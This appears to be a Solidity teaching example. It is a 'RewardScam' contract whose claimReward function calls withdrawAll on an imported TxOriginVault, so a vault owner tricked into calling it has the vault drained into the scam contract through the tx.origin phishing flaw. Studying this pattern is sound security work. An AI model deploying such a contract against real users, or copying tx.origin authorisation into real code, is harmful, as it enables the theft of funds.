// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {TxOriginVault} from "./TxOriginVault.sol";

contract RewardScam {
    TxOriginVault public vault;

    constructor(address _vault) {
        vault = TxOriginVault(_vault);
    }

    function claimReward() external {
        vault.withdrawAll();
    }

    receive() external payable {}
}
